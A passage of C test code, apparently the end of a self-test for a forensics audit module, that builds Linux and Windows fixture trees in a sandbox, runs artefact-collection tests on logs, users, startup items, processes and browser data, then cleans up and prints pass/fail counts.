        snprintf(g_old_root, sizeof(g_old_root), "%s", old);
        g_had_old_root = 1;
    }

    /* Linux 夹具组 */
    setenv("CCS_AUDIT_ROOT", g_sandbox, 1);
    build_linux_fixture();
    test_cluster_pure();
    test_install_time_linux();
    test_timeline_linux();
    test_cluster_linux();
    test_users_linux();
    test_logs_linux();
    test_find_media_search_startup_linux();
    cfg_reset();

    /* Windows 夹具组：同一沙箱根内另建 C/ 树（Linux 夹具文件仍在，
     * 但 Windows 分支只走 C:/...，互不干扰；散布 mtime 已覆盖全树）。 */
    build_win_fixture();
    test_windows_available();
    test_users_win();
    test_logs_win();
    test_startup_win();
    test_procs_win();
    test_browser_win();
    test_find_media_search_win();
    test_timeline_cluster_win();
    cfg_reset();

    if (g_had_old_root) setenv("CCS_AUDIT_ROOT", g_old_root, 1);
    else unsetenv("CCS_AUDIT_ROOT");
    rm_rf(g_sandbox);
    printf("selftest_m4_forensics: PASS %d FAIL %d SKIP %d\n", g_pass, g_fail, g_skip);
}
